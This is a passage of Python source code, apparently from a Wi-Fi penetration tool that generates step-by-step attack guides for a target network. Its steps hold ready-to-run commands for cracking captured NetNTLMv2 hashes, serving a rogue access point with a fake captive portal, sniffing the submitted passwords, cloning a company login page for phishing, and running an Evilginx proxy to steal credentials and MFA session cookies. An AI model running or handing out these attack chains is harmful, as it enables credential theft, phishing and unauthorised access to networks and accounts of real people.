                        expect="NTLMv2-SSP Hash in Responder-Session.log",
                        risk=INTRUSIVE, technique="E8",
                    ),
                    Step(
                        "HP.3", T4, "Crack the NetNTLMv2 hash",
                        "Mode 5600.",
                        ["grep NTLMv2 logs/Responder-Session.log | grep Hash | awk '{print $9}' "
                         f"> {ctx.workdir}/responder.5600",
                         f"hashcat -a 0 -m 5600 {ctx.workdir}/responder.5600 {ctx.wordlist} --force",
                         f"hashcat -m 5600 {ctx.workdir}/responder.5600 --show"],
                        expect="...:password",
                        risk=PASSIVE, technique="E8",
                    ),
                ],
            )
        )
        alts.append(
            _alt_from_steps(
                "E9", "Captive-portal phishing (the victim types the password)", "a client probes an absent SSID",
                [
                    Step(
                        "PF.1", T3, "Serve a fake login page",
                        "The victim sees a login page on the familiar SSID and types the password "
                        "into your form.",
                        [f"cd /root/tools/eaphammer && sudo python3 ./eaphammer --essid \"{phish_ssid}\" "
                         f"--interface {ctx.iface2} --captive-portal"],
                        expect="the victim sees the portal; credentials in logs/*.log",
                        risk=INTRUSIVE, technique="E9",
                    ),
                    Step(
                        "PF.2", T4, "Watch the POST live",
                        "The form is plain HTTP: the POST body shows username and password.",
                        [f"sudo tshark -i {ctx.iface2} -Y \"http.request.method == \\\"POST\\\"\" "
                         "-T fields -e http.file_data"],
                        expect="username=...&password=...",
                        risk=PASSIVE, technique="E9",
                    ),
                ],
            )
        )
        alts.append(
            _alt_from_steps(
                "E10", "Clone the real login page", "you saw the real portal page and want a convincing clone",
                [
                    Step(
                        "CP.1", T4, "Mirror the page",
                        "wget -r downloads HTML/CSS/images and -k rewrites the links.",
                        [f"mkdir -p {ctx.workdir}/portal-clone && cd {ctx.workdir}/portal-clone && "
                         "wget -r -k -l 10 -p https://login.company.com"],
                        expect="login.company.com/index.html plus assets",
                        technique="E10",
                    ),
                    Step(
                        "CP.2", T3, "Serve the clone on the rogue AP",
                        "Copy the clone into eaphammer's captive_portal payload directory and start "
                        "--captive-portal again.",
                        [f"cp -r {ctx.workdir}/portal-clone/login.company.com/* "
                         "/root/tools/eaphammer/payloads/captive_portal/"],
                        expect="index.html in place; the victim sees the real-looking page",
                        risk=ACTIVE, technique="E10",
                    ),
                ],
            )
        )
        alts.append(
            _alt_from_steps(
                "E11", "Evilginx transparent proxy (HTTPS + MFA)", "the login page is HTTPS or behind MFA",
                [
                    Step(
                        "EG.1", T3, "Proxy the real site",
                        "Evilginx sits in front of the real site so the victim completes the real "
                        "login; you capture the credentials and session cookie.",
                        ["evilginx -p phishlets/"],
                        expect="the victim logs in on the real site through the proxy; creds + cookie in the log",
                        technique="E11",
                    )
                ],
            )
        )
    alts.append(
        _alt_from_steps(
            "E12", "EAP-SIM/AKA IMSI", "Passpoint / SIM-based 802.1X",
            [
                Step(
                    "SI.1", T4, "Read the IMSI from the identity",
                    "SIM networks send the IMSI in clear in EAP-Response/Identity.",
                    [f"tshark -r {cap} -Y \"eap.identity\" -T fields -e eap.identity | sort -u"],
                    expect="15-digit IMSI + realm",
                    technique="E12",
                )
            ],
        )
    )
    return phases, alts, used, available


def _enterprise_connect(ctx: _Ctx, *, eap: str, phase2: str | None = None) -> list[Step]:
    lines = [
        f"cat > {ctx.conf} <<'EOF'",
        "network={",
        f'    ssid="{ctx.ssid}"',
        "    scan_ssid=1",
        "    key_mgmt=WPA-EAP",
        f"    eap={eap}",
        '    identity="<DOMAIN\\user>"',
        '    password="<PASSWORD>"',
    ]
    if phase2:
        lines.append(f'    phase2="{phase2}"')
    lines += ["}", "EOF"]
    return [
        Step(
            "3.1",
            T3,
            "Write the 802.1X profile",
            "wpa_supplicant joins with EAP. Replace <DOMAIN\\user> and <PASSWORD> with the "
            "identity from step 1.2 and the password you recovered.",
            ["\n".join(lines)],
            expect=f"{ctx.conf} created",
            technique="E14",
        ),
        Step(
            "3.2",
            T3,
            "Connect and get an address",
            "Bring the adapter up in managed mode, run the EAP exchange and take a DHCP lease.",
            [
                "sudo pkill wpa_supplicant",
                f"sudo iw dev {ctx.iface2} set type managed",
                f"sudo ip link set {ctx.iface2} up",
                f"sudo wpa_supplicant -Dnl80211 -i {ctx.iface2} -c {ctx.conf} -B",
                f"sudo dhclient {ctx.iface2} -v",
                f"ip a show {ctx.iface2}",
            ],
            expect="CTRL-EVENT-EAP-SUCCESS then CTRL-EVENT-CONNECTED and an inet address",
            if_fail="EAP authentication failed → try eap=TTLS (phase2=auth=MSCHAPV2) or remove the phase2 line",
            technique="E14",
        ),
    ]


# ---------------------------------------------------------------------------
# OWE
# ---------------------------------------------------------------------------


def _owe_branch(ctx: _Ctx) -> tuple[list[Phase], list[Alternative], set[str], set[str]]:
    used = {"F1", "P1", "P2", "P3", "C12"}
    phases: list[Phase] = []
    join = [
        Step(
            "1.1",
            T3,
            "Write the OWE profile",
            "OWE encrypts without a password: key_mgmt=OWE and PMF.",
            [
                f"cat > {ctx.conf} <<'EOF'\nnetwork={{\n    ssid=\"{ctx.ssid}\"\n    key_mgmt=OWE\n"
                "    ieee80211w=2\n    scan_ssid=1\n}\nEOF"
            ],
            expect=f"{ctx.conf} created",
            technique="F1",
        ),
        Step(
            "1.2",
            T3,
            "Join and take an address",
            "No secret to crack — just associate and ask for DHCP.",
            [
                "sudo pkill wpa_supplicant",
                f"sudo iw dev {ctx.iface2} set type managed",
                f"sudo ip link set {ctx.iface2} up",
                f"sudo wpa_supplicant -Dnl80211 -i {ctx.iface2} -c {ctx.conf} -B",
                f"sudo dhclient {ctx.iface2} -v",
                f"ip a show {ctx.iface2}",
            ],
            expect="CTRL-EVENT-CONNECTED and an inet address",
            if_fail="'Association failed' → try ieee80211w=1",
            technique="F1",
        ),
    ]
    phases.append(Phase("P1", "Join the OWE network", "Encrypted but no password: connect directly.", join))
    phases.append(_post_phase(ctx, key_known=False))
    return phases, [], used, set()


# ---------------------------------------------------------------------------


def _coverage(used: set[str], available: set[str]) -> list[CoverageRow]:
    rows: list[CoverageRow] = []
    for tech in TECHNIQUES:
        if tech.id in used:
            status, reason = USED, "in the main path"
        elif tech.id in available:
            status, reason = ALTERNATIVE, "offered as an alternative"
        else:
            status, reason = NOT_APPLICABLE, tech.when
        rows.append(CoverageRow(tech.id, tech.name, tech.branch, status, reason))
    return rows


def _facts(target: Target, pcap: str | None, eap: tuple[str, ...]) -> list[str]:
    bits: list[str] = []
    enc = target.encryption or "unknown"
    bits.append(f"encryption: {enc}" + (" (transition: PSK + SAE)" if target.transition else ""))
    if target.wps:
        bits.append("WPS: enabled")
    else:
        bits.append("WPS: no WPS information element")
    bits.append("PMF: " + ("required (deauth will fail)" if target.pmf else "not required"))
    if target.clients:
        bits.append(f"clients seen: {len(target.clients)} ({', '.join(target.clients[:4])}"
                    + ("…" if len(target.clients) > 4 else "") + ")")
    else:
        bits.append("clients seen: none")
    if target.handshake:
        bits.append("handshake: already in the capture")
    if target.pmkid:
        bits.append("PMKID: already in the capture")
    if not (target.handshake or target.pmkid):
        bits.append("key material: not captured yet")
    if eap:
        bits.append("EAP methods seen: " + ", ".join(eap))
    if target.ssid:
        bits.append(f"SSID: {target.ssid!r}")
    else:
        bits.append("SSID: hidden / not known")
    if pcap:
        bits.append(f"capture being used: {pcap}")
    return bits


def _branch_of(target: Target) -> str:
    return branch_for(target.encryption or "unknown", transition=target.transition)


def build_guide(
    target: Target,
    *,
    iface: str = "wlan0mon",
    iface2: str = "wlan1",
    wordlist: str = "/usr/share/wordlists/rockyou.txt",
    workdir: str = "~/wifi",
    pcap: str | None = None,
    eap: list[str] | tuple[str, ...] = (),
    probed_ssid: str | None = None,
) -> Guide:
    """Build the step-by-step guide for one target."""
    branch = _branch_of(target)
    eap_norm = tuple(sorted({e.lower() for e in eap if e}))
    ctx = _Ctx(
        bssid=target.bssid.lower(),
        ssid=target.ssid or "",
        channel=target.channel,
        iface=iface,
        iface2=iface2,
        wordlist=wordlist,
        workdir=workdir.rstrip("/"),
        slug=_slug(target.ssid or target.bssid),
        pcap=pcap,
        has_handshake=target.handshake,
        has_pmkid=target.pmkid,
        clients=sorted(c.lower() for c in target.clients),
        wps=target.wps,
        pmf=target.pmf,
        transition=target.transition,
        hidden=target.hidden or not target.ssid,
        eap=eap_norm,
        probed_ssid=probed_ssid,
    )

    if branch == BR_OPEN:
        phases, alts, used, available = _open_branch(ctx)
    elif branch == BR_WEP:
        phases, alts, used, available = _wep_branch(ctx)
    elif branch in (BR_WPA3, BR_WPA3_TRANSITION):
        phases, alts, used, available = _wpa3_branch(ctx)
    elif branch == BR_ENTERPRISE:
        phases, alts, used, available = _enterprise_branch(ctx)
    elif branch == BR_OWE:
        phases, alts, used, available = _owe_branch(ctx)
    else:
        phases, alts, used, available = _wpa2_branch(ctx)

    # The prep phase is always first: every branch touches the radio.
    prep = _prep_phase(ctx)
    used = set(used)
    if ctx.hidden:
        prep.steps.append(_hidden_ssid_step(ctx))
        used.add("A0")
    phases = [prep, *phases]

    warnings: list[str] = []
    if branch == BR_WPA3 and not ctx.transition:
        warnings.append(
            "WPA3-only: there is no offline attack. The only path is online guessing (wacker), "
            "which is slow — do not promise a crack."
        )
    if ctx.hidden:
        warnings.append("SSID is hidden: some commands need the real name (probe first).")
    if not target.channel:
        warnings.append("the target's channel is unknown — run `airwarden focus` on the CSV first.")
    if branch == BR_ENTERPRISE and not eap_norm:
        warnings.append(
            "EAP method unknown: the plan assumes PEAP/TTLS (the most common); run step 1.1 to confirm."
        )
    if ctx.pmf and branch in (BR_WPA2, BR_WPA3_TRANSITION):
        warnings.append("PMF is required: deauth (C2) will not work — use the PMKID path.")

    terminals = [
        (T1, f"capture — monitor interface {iface} (airodump-ng, hcxdumptool, reaver)"),
        (T2, f"injection — same monitor interface {iface} (aireplay-ng, mdk4, wacker)"),
        (T3, f"second adapter {iface2} — managed mode (wpa_supplicant, hostapd-mana, eaphammer, dhclient)"),
        (T4, "offline — no adapter (hcxpcapngtool, hashcat, aircrack-ng, tshark)"),
    ]
    heading = (
        f"{target.ssid or '<hidden>'} ({ctx.bssid}) — channel {target.channel or '?'} — {branch}"
    )
    guide = Guide(
        bssid=ctx.bssid,
        ssid=target.ssid,
        channel=target.channel,
        encryption=target.encryption,
        branch=branch,
        heading=heading,
        facts=_facts(target, pcap, eap_norm),
        terminals=terminals,
        phases=phases,
        alternatives=alts,
        coverage=_coverage(used, available),
        warnings=warnings,
    )
    return guide



def _cmd_lines(cmd: str, indent: str) -> list[str]:
    """Render one command block: ``$`` on the first line, plain indent on continuation lines."""
    lines = cmd.splitlines() or [""]
    out = [f"{indent}$ {lines[0]}"]
    out.extend(f"{indent}  {line}" for line in lines[1:])
    return out

def guide_to_text(guide: Guide) -> str:
    """Plain-text rendering (for ``--out`` and for pasting into notes)."""
    out: list[str] = []
    out.append(f"TARGET  {guide.heading}")
    out.append("")
    out.append("WHAT WE KNOW")
    for fact in guide.facts:
        out.append(f"  - {fact}")
    if guide.warnings:
        out.append("")
        out.append("WARNINGS")
        for w in guide.warnings:
            out.append(f"  ! {w}")
    out.append("")
    out.append("TERMINALS")
    for tid, role in guide.terminals:
        out.append(f"  {tid}  {role}")
    for phase in guide.phases:
        out.append("")
        out.append(f"PHASE {phase.id} — {phase.name}")
        out.append(f"  goal: {phase.goal}")
        for step in phase.steps:
            out.append("")
            out.append(f"  [{step.id}] ({step.terminal}) {step.title}  [{step.risk}]")
            out.append(f"      {step.explain}")
            for cmd in step.commands:
                out.extend(_cmd_lines(cmd, "      "))
            if step.expect:
                out.append(f"      expect: {step.expect}")
            if step.if_fail:
                out.append(f"      if not: {step.if_fail}")
    if guide.alternatives:
        out.append("")
        out.append("ALTERNATIVES (use when the main path fails)")
        for alt in guide.alternatives:
            out.append("")
            out.append(f"  {alt.technique} — {alt.name}  (when: {alt.when})")
            for step in alt.steps:
                out.append(f"    [{step.id}] ({step.terminal}) {step.title}")
                for cmd in step.commands:
                    out.extend(_cmd_lines(cmd, "        "))
                if step.expect:
                    out.append(f"        expect: {step.expect}")
    out.append("")
    used = [c for c in guide.coverage if c.status == USED]
    alt = [c for c in guide.coverage if c.status == ALTERNATIVE]
    na = [c for c in guide.coverage if c.status == NOT_APPLICABLE]
    out.append(f"COVERAGE  {len(guide.coverage)} techniques: {len(used)} used, "
               f"{len(alt)} alternatives, {len(na)} not applicable")
    for row in guide.coverage:
        out.append(f"  {row.id:<4} {row.status:<12} {row.name} [{row.reason}]")
    return "\n".join(out)
